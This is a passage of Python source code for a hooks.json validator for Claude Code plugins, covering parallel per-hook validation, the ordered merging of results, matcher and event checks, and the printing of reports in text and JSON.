# `scan_one_hook` (top-level, pickleable) instantiates a FRESH
# `HookValidationReport`, runs `validate_single_hook` against it, then
# returns `report.results` — a list of `ValidationResult` dataclasses,
# themselves pickleable. The main process merges those lists back into the
# caller's report in input order so the final result is identical to a
# serial walk (modulo the per-hook INFO header which is emitted upfront
# before the parallel batch).
#
# An env-var escape hatch (`CPV_HOOK_PARALLEL=0`) forces the serial path for
# parity testing and for debugging — when set the harness is bypassed and
# `validate_single_hook` is called inline. Default behavior (env unset OR
# "1") is parallel.


@dataclass(frozen=True)
class _HookWorkUnit:
    """One leaf hook plus the context needed to validate it in a worker.

    `hooks_json_data` carries the entire parsed hooks.json so per-hook checks
    (specifically `reconcile_python_runtime_deps`) can look at sibling events
    — e.g. a UserPromptSubmit hook that invokes a venv python needs to know
    whether a SessionStart hook elsewhere in the same file installs it.

    All fields are pickleable (dicts of primitives, strings, Path-or-None).
    Path is converted to its string form to dodge any Path-pickling quirks on
    Windows worker processes, then reconstructed inside `scan_one_hook`.
    """

    hook_path_str: str
    hook: dict[str, Any]
    event_name: str
    plugin_root_str: str | None
    hooks_json_data: dict[str, Any]
    # Insertion order — used by the caller to slot results back into the
    # report in deterministic position.
    order_index: int


def scan_one_hook(unit: _HookWorkUnit) -> list[ValidationResult]:
    """Top-level pickleable worker: validate ONE leaf hook.

    Builds a fresh `HookValidationReport`, runs `validate_single_hook`
    against it, returns `report.results` — a list of `ValidationResult`
    dataclasses that the main process appends to its own report.

    Returning a list (not the report itself) is deliberate: `ValidationReport`
    holds `valid_items` / `failed_items` lists that may contain arbitrary
    plugin-author objects which may not pickle cleanly across the worker
    boundary. `ValidationResult` is a simple dataclass of primitives —
    always pickleable.

    The bool return of `validate_single_hook` is NOT propagated here — its
    only consumer (`validate_matcher_block`'s `all_valid` flag) can recover
    the same answer by inspecting the returned results for CRITICAL/MAJOR
    entries that block the hook (see the merge logic in
    `_validate_hooks_in_matcher_block`).
    """
    plugin_root = Path(unit.plugin_root_str) if unit.plugin_root_str else None
    fresh = HookValidationReport(hook_path=unit.hook_path_str)
    validate_single_hook(
        unit.hook,
        unit.event_name,
        plugin_root,
        fresh,
        unit.hooks_json_data,
    )
    return fresh.results


def _hook_parallel_enabled() -> bool:
    """Read the CPV_HOOK_PARALLEL env-var.

    Returns False when the env var is set to "0" / "false" / "no"
    (case-insensitive) — the serial path is taken. Any other value, or
    no value at all, returns True (default = parallel).

    This is the only switch — `n_workers` is left at the harness default
    (os.cpu_count()) which is the right call for hook validation:
    per-hook work is CPU-bound (AST walks, regex) plus subprocess linters,
    and the harness needs enough workers to keep the linters concurrent.
    """
    val = os.environ.get("CPV_HOOK_PARALLEL")
    if val is None:
        return True
    return val.strip().lower() not in {"0", "false", "no", "off"}


def _validate_hooks_in_matcher_block(
    hooks: list[Any],
    event_name: str,
    plugin_root: Path | None,
    report: HookValidationReport,
    hooks_json_data: dict[str, Any] | None,
) -> bool:
    """Run validate_single_hook over every leaf hook in a matcher block.

    Serial when `CPV_HOOK_PARALLEL=0`, otherwise parallel via the shared
    `parallel_scan` harness. The serial path is the legacy code; the
    parallel path constructs work units, runs the harness, then merges
    per-hook `ValidationResult` lists back into `report.results` in input
    order so the final order is identical to a serial walk.

    Returns `all_valid` — True iff every hook validated cleanly (no CRITICAL,
    no MAJOR added). The original `validate_single_hook` boolean return was
    True iff no early CRITICAL was raised — but downstream consumers
    (`validate_event_hooks`) use this purely to decide whether to emit the
    final "All hooks valid" PASSED line. We preserve that signal by checking
    the merged results.
    """
    n = len(hooks)
    anchor_index = len(report.results)  # for the final CRITICAL-tail scan

    if not _hook_parallel_enabled():
        # Serial path — kept BIT-IDENTICAL to the pre-task-384 behavior.
        # Used by the parity regression test (which runs both paths and
        # asserts the ValidationResult sequences match exactly). Each hook
        # gets its INFO header emitted IMMEDIATELY before its findings, so
        # the result order in the report is:
        #   INFO1, [hook1 findings...], INFO2, [hook2 findings...], ...
        for i, hook in enumerate(hooks):
            report.info(f"Validating hook {i + 1} of {n}...")
            validate_single_hook(hook, event_name, plugin_root, report, hooks_json_data)
        return not _has_blocking_results_after(report, anchor_index)

    # Parallel path. To preserve EXACTLY the same result-list order as
    # the serial path (parity invariant required by the spec and pinned
    # by test_parallel_vs_serial_identical_output), we:
    #   1. Collect per-hook findings INTO PER-HOOK LISTS (not directly into
    #      report.results) — non-dict hooks are validated inline, dict
    #      hooks go through the parallel scan.
    #   2. Emit each hook's INFO header + its findings in input order, in
    #      a single serial merge pass after the parallel batch completes.
    # Building work units upfront also lets us preserve the order-index
    # mapping so a future change in the harness's ordering (e.g. an
    # accidental reorder by completion time) would surface as a parity
    # test failure rather than as silent reordering.
    plugin_root_str = str(plugin_root) if plugin_root is not None else None
    json_data = hooks_json_data if hooks_json_data is not None else {}

    # per_hook_results[i] = list[ValidationResult] for hooks[i]. We fill
    # non-dict entries inline (cheap, no worker overhead, lets
    # validate_single_hook own the CRITICAL emission semantics) and dict
    # entries via the parallel batch below.
    per_hook_results: list[list[ValidationResult]] = [[] for _ in range(n)]
    work_units: list[_HookWorkUnit] = []
    work_unit_indices: list[int] = []  # parallel slot in per_hook_results
    for i, hook in enumerate(hooks):
        if not isinstance(hook, dict):
            sub = HookValidationReport(hook_path=report.hook_path)
            validate_single_hook(hook, event_name, plugin_root, sub, hooks_json_data)
            per_hook_results[i] = sub.results
            continue
        work_units.append(
            _HookWorkUnit(
                hook_path_str=report.hook_path,
                hook=hook,
                event_name=event_name,
                plugin_root_str=plugin_root_str,
                hooks_json_data=json_data,
                order_index=i,
            )
        )
        work_unit_indices.append(i)

    if work_units:
        scan_results = parallel_scan(work_units, scan_one_hook)
        for slot, sr in zip(work_unit_indices, scan_results, strict=True):
            if sr.error is not None:
                # A worker raised — spec mandates "surface as a per-file
                # WARNING in the report (don't crash the whole validator)".
                # We attach the warning to this hook's slot so it surfaces
                # in the correct position in the merged output.
                per_hook_results[slot] = [
                    ValidationResult(
                        level="WARNING",
                        message=f"Hook worker raised during parallel scan: {sr.error}",
                        file=report.hook_path,
                    )
                ]
                continue
            per_hook_results[slot] = sr.findings

    # Merge per-hook results back into the main report in input order,
    # interleaving each hook's "Validating hook N of M..." INFO header
    # before its findings. This produces a result sequence identical to
    # the serial path (verified by the parity test).
    for i in range(n):
        report.info(f"Validating hook {i + 1} of {n}...")
        report.results.extend(per_hook_results[i])

    return not _has_blocking_results_after(report, anchor_index)


def _has_blocking_results_after(report: ValidationReport, anchor_index: int) -> bool:
    """True iff `report.results[anchor_index:]` contains any CRITICAL.

    Matches the original `validate_single_hook` False-return semantics:
    the serial code returned False only on CRITICAL paths (root not dict,
    missing 'type', invalid type, missing required field in
    validate_command_hook/validate_prompt_hook/validate_http_hook/
    validate_mcp_tool_hook). MAJOR alone did NOT flip False — only the
    early CRITICAL early-returns did. So the merged check is CRITICAL-only.
    """
    return any(r.level == "CRITICAL" for r in report.results[anchor_index:])


def validate_matcher_block(
    matcher_block: Any,
    event_name: str,
    plugin_root: Path | None,
    report: HookValidationReport,
    hooks_json_data: dict[str, Any] | None = None,
) -> bool:
    """Validate a matcher block (contains matcher and hooks array)."""
    if not isinstance(matcher_block, dict):
        report.critical(f"Matcher block must be an object, got {type(matcher_block).__name__}")
        return False

    # Validate matcher (optional)
    matcher = matcher_block.get("matcher")
    if not validate_matcher(matcher, event_name, report):
        return False

    # Validate hooks array (required)
    if "hooks" not in matcher_block:
        report.critical("Matcher block missing required 'hooks' array")
        return False

    hooks = matcher_block["hooks"]
    if not isinstance(hooks, list):
        report.critical(f"'hooks' must be an array, got {type(hooks).__name__}")
        return False

    if not hooks:
        report.minor("'hooks' array is empty")
        return True

    # Validate each hook — serial-or-parallel based on CPV_HOOK_PARALLEL.
    # Parallel path uses the shared `parallel_scan` harness from
    # `cpv_parallel_runner` (task #384). Results merge into `report` in
    # input order so per-hook findings appear after their corresponding
    # "Validating hook N of M..." INFO header — identical sequencing to
    # the pre-parallelization serial loop.
    return _validate_hooks_in_matcher_block(hooks, event_name, plugin_root, report, hooks_json_data)


def validate_event_hooks(
    event_name: str,
    event_config: Any,
    plugin_root: Path | None,
    report: HookValidationReport,
    hooks_json_data: dict[str, Any] | None = None,
) -> bool:
    """Validate all hooks for a specific event."""
    if not isinstance(event_config, list):
        report.critical(f"Event config for '{event_name}' must be an array, got {type(event_config).__name__}")
        return False

    if not event_config:
        report.info(f"No hooks configured for {event_name}")
        return True

    report.info(f"Validating {len(event_config)} matcher block(s) for {event_name}")

    # Anchor the results list so the "All hooks valid" gate can see EVERY
    # finding this event produced (CRITICAL or MAJOR), not just the CRITICALs.
    event_anchor = len(report.results)

    all_valid = True
    for i, matcher_block in enumerate(event_config):
        report.info(f"Matcher block {i + 1}...")
        if not validate_matcher_block(matcher_block, event_name, plugin_root, report, hooks_json_data):
            all_valid = False

    # `all_valid` preserves the legacy boolean-return contract (driven by
    # validate_matcher_block, which flips False only on CRITICAL via
    # _has_blocking_results_after — pinned by test_validate_event_hooks_*).
    # The user-facing "All hooks valid" PASSED line, however, must NOT lie:
    # a MAJOR finding (e.g. "Script not found") leaves all_valid True but
    # means the hooks are NOT all valid. Gate the cosmetic line on the
    # absence of any CRITICAL *or* MAJOR added while validating this event
    # so the report can never simultaneously say "All hooks valid" and carry
    # a blocking finding for the same event (audit code #43).
    event_blocking = any(r.level in ("CRITICAL", "MAJOR") for r in report.results[event_anchor:])
    if all_valid and not event_blocking:
        report.passed(f"All hooks valid for {event_name}")

    return all_valid


def validate_hooks(
    hook_path: Path,
    plugin_root: Path | None = None,
) -> HookValidationReport:
    """Validate a complete hooks.json file.

    Args:
        hook_path: Path to the hooks.json file
        plugin_root: Optional plugin root directory for resolving paths

    Returns:
        ValidationReport with all results
    """
    report = HookValidationReport(hook_path=str(hook_path))

    # Parse JSON
    data = validate_json_structure(hook_path, report)
    if data is None:
        return report

    return validate_hooks_data(data, plugin_root, report)


def validate_hooks_data(
    data: Any,
    plugin_root: Path | None,
    report: HookValidationReport,
) -> HookValidationReport:
    """Validate an already-parsed hooks config (the ``{"hooks": {...}}`` document).

    Split out of ``validate_hooks`` so hooks declared INLINE in plugin.json run
    through exactly the same per-hook checks as ``hooks/hooks.json`` — before
    this, the inline object skipped every tier / PermissionRequest / quoting
    check (CC loads both forms identically, so CPV must judge them identically).
    """
    # Validate top-level structure
    if not validate_top_level_structure(data, report):
        return report

    # v2.1.287 mods: validate the `modules` array here, BEFORE the hooks-dict
    # early-return below — a bare mod file has `modules` and NO `hooks`, so a
    # call placed after the guard would never run for the very shape it
    # exists to validate (TRDD-TLCJ9LPE item 8).
    validate_modules_entry(data, plugin_root, report)

    # Validate each event. Pass the parsed top-level document through so
    # per-event checks (runtime-dep reconciliation, specifically) can look at
    # sibling events — e.g. a UserPromptSubmit hook that invokes
    # ${CLAUDE_PLUGIN_DATA}/.venv/bin/python needs to know whether a
    # SessionStart hook elsewhere in the same file sets up that venv.
    # v2.1.287 mods: bare mod file has `modules`, no `hooks` map — nothing
    # to walk (validate_top_level_structure already accepted it).
    hooks = data.get("hooks")
    if not isinstance(hooks, dict):
        return report
    for event_name, event_config in hooks.items():
        if not validate_event_name(event_name, report):
            continue

        validate_event_hooks(event_name, event_config, plugin_root, report, hooks_json_data=data)

    return report


def print_results(report: HookValidationReport, verbose: bool = False) -> None:
    """Print validation results in human-readable format."""
    # ANSI colors
    colors = COLORS

    # Count by level
    counts = {"CRITICAL": 0, "MAJOR": 0, "MINOR": 0, "NIT": 0, "WARNING": 0, "INFO": 0, "PASSED": 0}
    for r in report.results:
        counts[r.level] += 1

    # Print header
    print("\n" + "=" * 60)
    print(f"Hook Validation: {report.hook_path}")
    print("=" * 60)

    # Print summary
    print("\nSummary:")
    crit = colors["CRITICAL"]
    maj = colors["MAJOR"]
    minor = colors["MINOR"]
    info = colors["INFO"]
    passed = colors["PASSED"]
    rst = colors["RESET"]

    print(f"  {crit}CRITICAL: {counts['CRITICAL']}{rst}")
    print(f"  {maj}MAJOR:    {counts['MAJOR']}{rst}")
    print(f"  {minor}MINOR:    {counts['MINOR']}{rst}")
    nit_c = colors["NIT"]
    warn_c = colors["WARNING"]
    print(f"  {nit_c}NIT:      {counts['NIT']}{rst}")
    print(f"  {warn_c}WARNING:  {counts['WARNING']}{rst}")
    if verbose:
        print(f"  {info}INFO:     {counts['INFO']}{rst}")
        print(f"  {passed}PASSED:   {counts['PASSED']}{rst}")

    # Print details
    print("\nDetails:")
    for r in report.results:
        if r.level == "PASSED" and not verbose:
            continue
        if r.level == "INFO" and not verbose:
            continue

        color = colors[r.level]
        file_info = f" ({r.file})" if r.file else ""
        line_info = f":{r.line}" if r.line else ""
        print(f"  {color}[{r.level}]{rst} {r.message}{file_info}{line_info}")

    # Print final status
    print("\n" + "-" * 60)
    if report.exit_code == 0:
        print(f"{passed}✓ Hook validation passed{rst}")
    elif report.exit_code == 1:
        print(f"{crit}✗ CRITICAL issues - hooks will not work{rst}")
    elif report.exit_code == 2:
        print(f"{maj}✗ MAJOR issues - significant problems{rst}")
    else:
        print(f"{minor}! MINOR issues - may affect behavior{rst}")

    print()


def print_json(report: HookValidationReport) -> None:
    """Print validation results as JSON."""
    output = {
        "hook_path": report.hook_path,
        "exit_code": report.exit_code,
        "counts": {
            "critical": sum(1 for r in report.results if r.level == "CRITICAL"),
            "major": sum(1 for r in report.results if r.level == "MAJOR"),
            "minor": sum(1 for r in report.results if r.level == "MINOR"),
            "info": sum(1 for r in report.results if r.level == "INFO"),
            "passed": sum(1 for r in report.results if r.level == "PASSED"),
            "nit": sum(1 for r in report.results if r.level == "NIT"),
            "warning": sum(1 for r in report.results if r.level == "WARNING"),
        },
        "results": [
            {
                "level": r.level,
                "message": r.message,
                "file": r.file,
                "line": r.line,
            }
            for r in report.results
        ],
    }
    print(json.dumps(output, indent=2))


def main() -> int:
    """Main entry point."""
    from cpv_validation_common import launcher_epilog

    parser = argparse.ArgumentParser(
        description="Validate a Claude Code hooks.json file.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=launcher_epilog("hook"),
    )
    parser.add_argument("hook_path", help="Path to the hooks.json file")
    parser.add_argument(
        "--plugin-root",
        help="Plugin root directory for resolving script paths",
    )
    parser.add_argument(
        "--verbose",
        "-v",
        action="store_true",
        help="Show all results including passed checks",
    )
    parser.add_argument("--json", action="store_true", help="Output as JSON")
    parser.add_argument(
        "--report", type=str, default=None, help="Save detailed report to file, print only summary to stdout"
    )
    parser.add_argument("--strict", action="store_true", help="Strict mode — NIT issues also block validation")
    args = parser.parse_args()

    hook_path = Path(args.hook_path).resolve()
    plugin_root = Path(args.plugin_root).resolve() if args.plugin_root else None

    # Early-exit errors: write minimal report if --report is specified
    early_error = None
    if not hook_path.exists():
        early_error = f"Error: {hook_path} does not exist"
    elif not hook_path.is_file():
        early_error = f"Error: {hook_path} is not a file (expected hooks.json)"
    elif hook_path.suffix != ".json":
        early_error = f"Error: {hook_path} is not a JSON file (expected hooks.json)"

    if early_error:
        if args.report:
            report_path = Path(args.report)
            report_path.parent.mkdir(parents=True, exist_ok=True)
            report_path.write_text(f"# Hook Validation\n\nCRITICAL: {early_error}\n", encoding="utf-8")
            print("Hook Validation: FAIL (critical)")
            print("  CRITICAL:1")
            print(f"  Report: {report_path}")
        else:
            print(early_error, file=sys.stderr)
        return 1

    report = validate_hooks(hook_path, plugin_root)

    if args.json:
        print_json(report)
    elif args.report:
        save_report_and_print_summary(
            report,
            Path(args.report),
            f"Hook Validation: {hook_path}",
            print_results,
            args.verbose,
            plugin_path=args.hook_path,
        )
    else:
        print_results(report, args.verbose)

    if args.strict:
        return report.exit_code_strict()
    return report.exit_code


if __name__ == "__main__":
    sys.exit(main())
